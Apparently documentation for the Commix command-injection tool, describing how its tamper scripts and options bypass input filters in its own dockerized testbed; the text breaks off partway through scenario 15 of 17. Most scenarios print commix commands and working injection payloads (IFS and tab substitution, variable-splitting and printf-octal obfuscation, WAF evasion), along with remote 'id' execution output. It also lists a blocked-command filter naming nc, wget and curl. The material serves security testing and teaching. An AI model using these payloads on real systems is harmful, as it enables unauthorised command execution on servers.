The following command injection filter bypass techniques are demonstrated using the official [dockerized version](https://hub.docker.com/r/commixproject/commix-testbed) of the Commix testbed. This Docker image provides a controlled environment to test various types of command injection vulnerabilities, including:
- Classic and Blind injections
- Injections through HTTP headers, cookies, JSON/XML payloads
- Obfuscated and filtered inputs

Using this testbed, researchers and security professionals can reliably reproduce bypasses and validate the effectiveness of web application firewalls (WAFs), input validation logic, and server-side filters in a safe environment. These examples showcase how Commix can automatically or manually evade common input sanitization techniques such as:

- Characters that are commonly blacklisted in shell execution (such as semicolon, pipe, or ampersand)
- Filters that only allow predefined commands
- Input fields that restrict the number of characters
- Filters that rely on encoding patterns

These scenarios help demonstrate how Commix's payload crafting, tampering techniques, and options can successfully bypass filters.

> [!NOTE]
> Every scenario below names the tamper script that answers its filter, which is what makes it clear
> *why* the filter falls. The whitespace ones do not have to be named to be found: where nothing is
> confirmed with a plain whitespace, commix asks whether to go around it and reaches for `space2ifs`
> itself (then `space2htab`, where `$` turns out to be filtered along with it), so those scenarios
> are confirmed without `--tamper` once the question is answered. Naming the script, as these
> examples do, skips the question and pins the payload to that one substitute from the start.

| #  | Scenario                                                                 | Blocking Mechanism Summary                                      |
|----|--------------------------------------------------------------------------|------------------------------------------------------------------|
| 1  | [lax_domain_name.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/lax_domain_name.php) | Allows only letters, digits, hyphens, and dots, rejecting shell characters |
| 2  | [nested_quotes.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/nested_quotes.php)   | Encloses input within several layers of quotes to complicate escaping |
| 3  | [no_space.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space.php)             | Strips all space characters from the input                      |
| 4  | [no_space_no_colon_no_pipe_no_ampersand.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php) | Removes spaces and several common shell metacharacters |
| 5  | [no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php) | Same as previous but also blocks variable expansion syntax |
| 6  | [no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php) | Disallows metacharacters used in shell commands but permits spacing |
| 7  | [no_white_chars.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars.php) | Removes all whitespace characters                              |
| 8  | [no_white_chars_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_start_alphanum.php) | Input must begin with a letter or number and contain no whitespace |
| 9  | [no_white_chars_stop_alnum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_stop_alnum.php) | Input must end with a non-letter or non-number character |
| 10 | [simple_stop_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_stop_alphanum.php) | Blocks inputs ending with a letter or number        |
| 11 | [simple_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_start_alphanum.php) | Requires input to start with a letter or number; nothing after that is checked |
| 12 | [multiple_os_commands_blacklisting.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/multiple_os_commands_blacklisting.php) | Detects and blocks known command names often used in exploits |
| 13 | [no_dash.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_dash.php) | Rejects a bare hyphen, meant to stop flag injection - every separator and substitution syntax still passes |
| 14 | [command_name_blacklist.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/command_name_blacklist.php) | Blocks a list of command names as whole words, run through the target's default (non-`bash`) shell |
| 15 | [waf_phpids.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/waf_phpids.php) | A converged WAF, in the spirit of DVWA's bundled PHPIDS, scores several weak signatures and blocks once their sum crosses a threshold |
| 16 | [no_letters.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_letters.php) | Rejects any ASCII letter outright, leaving digits, separators and quoting untouched |
| 17 | [no_symbols_eval.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_symbols_eval.php) | Rejects a quote, a digit, `_`, `$`, `;` and a space all at once, against a PHP `eval()` sink |


## Contents

- [1. lax_domain_name.php](#1-lax_domain_namephp)
- [2. nested_quotes.php](#2-nested_quotesphp)
- [3. no_space.php](#3-no_spacephp)
- [4. no_space_no_colon_no_pipe_no_ampersand.php](#4-no_space_no_colon_no_pipe_no_ampersandphp)
- [5. no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](#5-no_space_no_colon_no_pipe_no_ampersand_no_dollarphp)
- [6. no_colon_no_pipe_no_ampersand_no_dollar.php](#6-no_colon_no_pipe_no_ampersand_no_dollarphp)
- [7. no_white_chars.php](#7-no_white_charsphp)
- [8. no_white_chars_start_alphanum.php](#8-no_white_chars_start_alphanumphp)
- [9. no_white_chars_stop_alnum.php](#9-no_white_chars_stop_alnumphp)
- [10. simple_stop_alphanum.php](#10-simple_stop_alphanumphp)
- [11. simple_start_alphanum.php](#11-simple_start_alphanumphp)
- [12. multiple_os_commands_blacklisting.php](#12-multiple_os_commands_blacklistingphp)
- [13. no_dash.php](#13-no_dashphp)
- [14. command_name_blacklist.php](#14-command_name_blacklistphp)
- [15. waf_phpids.php](#15-waf_phpidsphp)
- [16. no_letters.php](#16-no_lettersphp)
- [17. no_symbols_eval.php](#17-no_symbols_evalphp)

---

#### 1. [lax_domain_name.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/lax_domain_name.php)  

**Blocking Mechanism:**  
The filter validates that the input is a valid domain name using a regex that only allows alphanumeric characters, dots, and hyphens, blocking spaces and shell special characters.  

**Blocking Mechanism Bypass:**  
Commix replaces the whole parameter value with its own random string, so a `--suffix` alone is not
enough here - the regex also anchors the *start* of the value to `\w+\.`, and the generated prefix
(e.g. `NFJ;echo...`) has no dot in it. A `--prefix` shaped like the start of a domain (e.g. `a.`) is
needed too, alongside a `--suffix` like `d.e.f` that fits the end of the pattern.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/lax_domain_name.php" \
--data="addr=127.0.0.1" \
--prefix="a." \
--suffix="d.e.f"
```

**PoC:** The POST `addr` parameter is the injection point.
Running the command above with `--os-cmd="id"` appended confirms exploitation - note that the
`--suffix`-only form shown in older versions of this example no longer identifies the injection point
against the current heuristics, since the built-in random prefix has no dot for `^\w+\.` to match.
Left unrestricted, commix confirms the parameter is injectable via all four techniques:

```text
Identified the following injection point with a total of 63 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: HQWa.;echo ZCMGNK$((19+60))$(echo ZCMGNK)ZCMGNK;d.e.f

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: HQWa.;NKP="$(echo BKNXIO)";if [ ${#NKP} -eq 6 ];then echo CGUWRD;fi;d.e.f

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: HQWa.;NKP=$(echo NNGUIG);NKP1=${#NKP};sleep $((5*(6==$NKP1)));d.e.f

 * Technique: File-based
 * Type: Blind command injection
 * Payload: HQWa.;echo PNUUWT >/var/www/commix-testbed.com/public_html/PNUUWT.txt;d.e.f
[22:51:50] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:51:50] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 2. [nested_quotes.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/nested_quotes.php)  

**Blocking Mechanism:**  
The input is enclosed within multiple nested quotes, making it difficult to escape and inject commands because each quote must be properly escaped.  

**Blocking Mechanism Bypass:**  
With `--level=3`, commix crafts payloads with escaping sequences, quote terminations, or concatenations to break out of nested quotes and inject commands effectively.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/nested_quotes.php" \
--data="addr=127.0.0.1" \
--level=3
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques:

```text
Identified the following injection point with a total of 301 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: YEE";echo NEANOK$((93+38))$(echo NEANOK)NEANOK;"

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: YEE";NYW="$(echo YESWVM)";if [ ${#NYW} -eq 6 ];then echo JOTTGR;fi;"

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: YEE";NYW=$(echo SJMNWG);NYW1=${#NYW};sleep $((5*(6==$NYW1)));"

 * Technique: File-based
 * Type: Blind command injection
 * Payload: YEE";echo IOBSTB >/var/www/commix-testbed.com/public_html/IOBSTB.txt;"
[22:53:11] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:53:11] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 3. [no_space.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space.php)  

**Blocking Mechanism:**  
All spaces are stripped from the input, preventing typical shell argument separation.  

**Blocking Mechanism Bypass:**  
Commix uses the `space2ifs` tamper script to replace spaces with the shell’s internal field separator `$IFS`, preserving argument separation without literal spaces.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_space.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the results-based, time-based, and file-based techniques (boolean-based does not confirm here):

```text
Identified the following injection point with a total of 66 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: IYX;echo${IFS}CBKZEB$((78+63))$(echo${IFS}CBKZEB)CBKZEB;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: IYX;ERL=$(echo${IFS}HVUHJP);ERL1=${#ERL};sleep${IFS}$((5*(6==$ERL1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: IYX;echo${IFS}ATXKYI${IFS}>/var/www/commix-testbed.com/public_html/ATXKYI.txt;
[22:53:58] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:53:58] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 4. [no_space_no_colon_no_pipe_no_ampersand.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php):

**Blocking Mechanism:**  
The filter removes spaces and common shell metacharacters like colon, pipe, and ampersand, blocking command chaining and argument separation.  

**Blocking Mechanism Bypass:**  
The `space2htab` tamper script replaces spaces with tabs, which act as separators without needing colon, pipe, or ampersand - letting every technique bypass this filter, file injection included.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php" \
--data="addr=127.0.0.1" \
--tamper="space2htab"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques - the `space2htab` tamper's literal tab/newline
characters satisfy the separator requirement without needing colon, pipe, or ampersand:

```text
Identified the following injection point with a total of 104 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: ERB\necho	GSOPBF$((52+44))$(echo	GSOPBF)GSOPBF\n

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: ERB\nWNV="$(echo	LDXYHW)"\nif	[	${#WNV}	-eq	6	]\nthen	echo	QWUARX\nfi\n

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: ERB\nWNV=$(echo	FHLTDM)\nWNV1=${#WNV}\nsleep	$((5*(6==$WNV1)))\n

 * Technique: File-based
 * Type: Blind command injection
 * Payload: ERB\necho	SQNUJZ	>/var/www/commix-testbed.com/public_html/SQNUJZ.txt\n
[22:50:28] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:50:28] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 5. [no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php)  

**Blocking Mechanism:**  
Same as previous but additionally blocks the dollar sign `$`, disallowing variable expansions.  

**Blocking Mechanism Bypass:**  
Only the file-based technique avoids `$` entirely - the other techniques' own confirmation payloads all rely on it. The `space2htab` tamper script replaces spaces with tabs.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php" \
--data="addr=127.0.0.1" \
--tamper="space2htab"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, only the
file-based technique confirms here, since results-based/boolean-based/time-based all rely on `$` in
their own confirmation payloads, which this filter blocks:

```text
Identified the following injection point with a total of 115 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: File-based
 * Type: Blind command injection
 * Payload: ZVP\necho	PZJIPB	>/var/www/commix-testbed.com/public_html/PZJIPB.txt\n
[22:55:11] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:55:11] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 6. [no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php)  
**Blocking Mechanism:**  

Spaces are allowed but `$`, `|`, `:`, and `&` are blocked, restricting common shell operations.  

**Blocking Mechanism Bypass:**  
Same as scenario 5 - only the file-based technique avoids `$`, so it's the one that bypasses this filter, with the `space2htab` tamper script replacing spaces with tabs.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php" \
--data="addr=127.0.0.1" \
--tamper="space2htab"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, only the
file-based technique confirms here, for the same reason as scenario 5 - the other techniques'
confirmation payloads need `$`, which this filter blocks:

```text
Identified the following injection point with a total of 115 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: File-based
 * Type: Blind command injection
 * Payload: KEX\necho	GWCYIB	>/var/www/commix-testbed.com/public_html/GWCYIB.txt\n
[22:55:31] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:55:31] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 7. [no_white_chars.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars.php)  

**Blocking Mechanism:**  
All whitespace characters are stripped, preventing command separation.  

**Blocking Mechanism Bypass:**  
Commix uses the `space2ifs` tamper to replace spaces with `$IFS`. Because `$IFS` expands to whitespace in shells, this effectively restores the necessary command separators without using literal whitespace characters.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_white_chars.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the results-based, time-based, and file-based techniques (boolean-based does not confirm here):

```text
Identified the following injection point with a total of 66 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: GPH;echo${IFS}RVDSJI$((96+74))$(echo${IFS}RVDSJI)RVDSJI;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: GPH;MVS=$(echo${IFS}NSGBPJ);MVS1=${#MVS};sleep${IFS}$((5*(6==$MVS1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: GPH;echo${IFS}HZWLJR${IFS}>/var/www/commix-testbed.com/public_html/HZWLJR.txt;
[22:56:35] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:56:35] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 8. [no_white_chars_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_start_alphanum.php)  

**Blocking Mechanism:**  
Input must start with an alphanumeric character and no spaces are allowed.  

**Blocking Mechanism Bypass:**  
Commix crafts payloads that start with an alphanumeric character to comply with the filter, while replacing spaces with `$IFS` using `space2ifs`tamper script, thus bypassing the whitespace restriction.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_white_chars_start_alphanum.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the results-based, time-based, and file-based techniques (boolean-based does not confirm here):

```text
Identified the following injection point with a total of 66 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: KWU;echo${IFS}LHZPFO$((56+71))$(echo${IFS}LHZPFO)LHZPFO;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: KWU;HKV=$(echo${IFS}KAHEME);HKV1=${#HKV};sleep${IFS}$((5*(6==$HKV1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: KWU;echo${IFS}EJOOYE${IFS}>/var/www/commix-testbed.com/public_html/EJOOYE.txt;
[22:57:26] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:57:26] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 9. [no_white_chars_stop_alnum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_white_chars_stop_alnum.php)  

**Blocking Mechanism:**  
Input must end with a non-alphanumeric character and spaces are disallowed.  

**Blocking Mechanism Bypass:**  
Commix generates payloads that respect the non-alphanumeric end character constraint, appending safe suffixes such as punctuation. Spaces are replaced with `$IFS` (via `space2ifs` tamper script) to circumvent whitespace filtering.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/no_white_chars_stop_alnum.php" \
--data="addr=127.0.0.1" \
--tamper="space2ifs"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, only the
results-based technique confirms here (boolean-based, time-based, and file-based do not):

```text
Identified the following injection point with a total of 9 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: XGX|echo${IFS}ULOTYX$((41+59))$(echo${IFS}ULOTYX)ULOTYX
[22:58:07] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:58:07] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 10. [simple_stop_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_stop_alphanum.php)  

**Blocking Mechanism:**  
Input ending with alphanumeric characters is blocked, preventing common payload suffixes.  

**Blocking Mechanism Bypass:**  
Commix appends non-alphanumeric suffixes (like semicolon `;` or whitespace) to the payload to pass the filter while preserving execution.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/simple_stop_alphanum.php" \
--data="addr=127.0.0.1"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the results-based, boolean-based, and file-based techniques (time-based does not confirm here):

```text
Identified the following injection point with a total of 67 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: LJB|echo AERYGF$((51+47))$(echo AERYGF)AERYGF

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: LJB\nPUR="$(echo LEVVGS)"\nif [ ${#PUR} -eq 6 ]\nthen echo DXPHRH\nfi\n

 * Technique: File-based
 * Type: Blind command injection
 * Payload: LJB\necho AHJTJK >/var/www/commix-testbed.com/public_html/AHJTJK.txt\n
[22:58:40] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:58:40] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 11. [simple_start_alphanum.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/simple_start_alphanum.php)

**Blocking Mechanism:**  
The value only has to *begin* with a word character (`/^\w+/`); nothing past that first run of
alphanumerics is checked at all.

**Blocking Mechanism Bypass:**  
Commix's random alphanumeric junk string already satisfies the anchor on its own, so nothing extra
is needed here - anything appended after it (the separator and the real command) goes straight
through unchecked.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/simple_start_alphanum.php" \
--data="addr=127.0.0.1"
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques:

```text
Identified the following injection point with a total of 63 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: DHA;echo XWJODT$((76+69))$(echo XWJODT)XWJODT;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: DHA;IJG="$(echo LHALSO)";if [ ${#IJG} -eq 6 ];then echo PAHNID;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: DHA;IJG=$(echo QBVYOF);IJG1=${#IJG};sleep $((5*(6==$IJG1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: DHA;echo QMGIZG >/var/www/commix-testbed.com/public_html/QMGIZG.txt;
[22:59:30] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[22:59:30] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 12. [multiple_os_commands_blacklisting.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/multiple_os_commands_blacklisting.php)  
This filter attempts to block known command names (like `echo`,`powershell`,`nc`,`whoami`, etc.) by inspecting keywords. Commix applies the `uninitializedvariable` tamper, which inserts uninitialized shell variables (e.g., `${AB}`, `${TB}` etc) between characters, obfuscating the command in a way that bypasses keyword detection while remaining syntactically valid to the shell.

```bash  
python commix.py --url="http://commix-testbed/scenarios/filters/multiple_os_commands_blacklisting.php" \
--data="addr=127.0.0.1" \
--tamper="uninitializedvariable"
```

---

#### 13. [no_dash.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_dash.php)  
A blind sink rejects the value outright if it contains a bare `-`, written to stop flag injection into `ping` (`--option`) rather than command chaining - every separator and both command-substitution syntaxes still pass through untouched. The harder edge is that a character blocked for what it does to one program's own argument parsing is still blocked everywhere else it appears: `-` breaks `test`'s own `-eq`/`-le`, which is what commix's own false-positive check and blind extraction are built from, reading `test 20 -eq 20` back as `test 20 eq 20` - a syntax error - on every attempt. `dashlesstest` rewrites equality as `=`/`!=` and ordering through `expr`'s own `<=`/`>=`/`<`/`>` (quoted, since unquoted they are shell redirections), none of which need a `-` of their own - scanning outward from the operator itself for the test's own boundary, since which side holds the plain number and which the longer expression is not the same from one technique's payload builder to the next.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/no_dash.php" --data="addr=127.0.0.1" --tamper="dashlesstest" --os-cmd="id"
```

**PoC (verified against commix-testbed, both time-based and boolean-based confirmed):**

```text
Identified the following injection point with a total of 8 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Time-based
 * Type: Blind command injection
[info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

```text
python commix.py --url="http://commix-testbed/scenarios/filters/no_dash.php" --data="addr=127.0.0.1" --tamper="dashlesstest" --technique=b --os-cmd="uname"

Parameter: addr (POST)
 * Technique: Boolean-based
 * Type: Blind command injection
[info] Executing operating system command: 'uname'.
Execution output: 'Linux'
```

**PoC:** The POST `addr` parameter is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques:

```text
Identified the following injection point with a total of 63 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: ${MJ}V${MJ}O${MJ}Y;${MJ}ec${MJ}h${MJ}o ${MJ}M${MJ}S${MJ}LD${MJ}ZA$((47+86))$(${MJ}ec${MJ}h${MJ}o ${MJ}M${MJ}S${MJ}LD${MJ}ZA)${MJ}M${MJ}S${MJ}LD${MJ}ZA;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: ${MJ}V${MJ}O${MJ}Y;GXT="$(${MJ}ec${MJ}h${MJ}o ${MJ}S${MJ}F${MJ}MA${MJ}L${MJ}X)";if [ ${#GXT} -${MJ}e${MJ}q 6 ];then ${MJ}ec${MJ}h${MJ}o ${MJ}T${MJ}F${MJ}R${MJ}I${MJ}K${MJ}V;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: ${MJ}V${MJ}O${MJ}Y;GXT=$(${MJ}ec${MJ}h${MJ}o ${MJ}X${MJ}R${MJ}W${MJ}H${MJ}G${MJ}X);GXT1=${#GXT};${MJ}s${MJ}l${MJ}e${MJ}e${MJ}p $((5*(6==$GXT1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: ${MJ}V${MJ}O${MJ}Y;${MJ}ec${MJ}h${MJ}o ${MJ}G${MJ}O${MJ}H${MJ}M${MJ}ZD >/${MJ}va${MJ}r/${MJ}w${MJ}w${MJ}w/c${MJ}o${MJ}m${MJ}m${MJ}i${MJ}x-${MJ}t${MJ}e${MJ}s${MJ}tb${MJ}ed.c${MJ}o${MJ}m/${MJ}p${MJ}ub${MJ}l${MJ}ic_${MJ}h${MJ}t${MJ}m${MJ}l/${MJ}G${MJ}O${MJ}H${MJ}M${MJ}ZD.${MJ}t${MJ}x${MJ}t;
[23:00:24] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[23:00:24] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 14. [command_name_blacklist.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/command_name_blacklist.php)  
A dozen common shell/recon command names (`cat`, `ls`, `wget`, `curl`, `nc`, `bash`, `python`, `perl`, `chmod`, `base64`, `id`, `whoami`, `uname`, `echo`, `sleep`) are blocked as whole words, case-insensitively - the list names programs, not syntax, so every separator, quote and `$(...)` itself still passes through untouched. Nothing here names a particular shell, so PHP's `exec()` reaches its own default, which on this (and most Debian/Ubuntu) targets is `dash`, not `bash`. `ansiquote`/`ansiquoteoctal` rewrite a command name as ANSI-C quoted hex/octal (`$'\143\141\164'`), which is `bash`/`ksh`/`zsh` syntax - used as a command name under `dash` it fails outright ("not found") rather than expanding. `printfoctal` rewrites the same names as a command substitution around `printf`'s own octal escapes (`$(printf '\143\141\164')`) instead, which is plain POSIX and reaches every blacklisted name commix's own payloads need, including `echo` and `sleep` - the one word nothing here hides it behind is `printf` itself, simply never listed.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/command_name_blacklist.php" --data="addr=127.0.0.1" --tamper="printfoctal"
```

**PoC:**

```text
Identified the following injection point(s) with a total of 67 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: $(printf '\102\121\115');$(printf '\145\143\150\157') $(printf '\115\130\120\122\116\126')$((24+57))$($(printf '\145\143\150\157') $(printf '\115\130\120\122\116\126'))$(printf '\115\130\120\122\116\126');

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: $(printf '\102\121\115');ZLO=$($(printf '\145\143\150\157') $(printf '\110\131\107\101\130\127'));ZLO1=${#ZLO};$(printf '\163\154\145\145\160') $((5*(6==$ZLO1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: $(printf '\102\121\115');$(printf '\145\143\150\157') $(printf '\120\111\102\107\120\130') >$(printf '\057\166\141\162\057\167\167\167\057\150\164\155\154\057\120\111\102\107\120\130\056\164\170\164');
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

---

#### 15. [waf_phpids.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/waf_phpids.php)  
A converged filter sits in front of the page itself, the way DVWA's own bundled PHPIDS integration scores a request rather than matching it against one rule - its own 403 and no app output at all once several independent signatures (a literal space, `${IFS}`, a bare shell metacharacter, `$(...)`, a bare hyphen, the word `sleep`) add up past a threshold. A space or `${IFS}` alone already crosses it; nothing else here does on its own, nor in combination. commix detects the block on the plain, untampered request, applies its first WAF-evasion tier automatically, and - finding that one still blocked, since its `space2ifs` substitution carries `${IFS}` right past the same signature it was meant to dodge - escalates on its own to the next tier, whose `space2htab` reaches a tab instead and needs no signature here to answer for.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/waf_phpids.php" --data="addr=127.0.0.1" --os-cmd="id"
```

**PoC (verified against commix-testbed, no options beyond the target needed):**

```text
[info] Checking whether some kind of WAF/IPS is protecting the target.
[warning] It seems some kind of WAF/IPS is protecting the target.
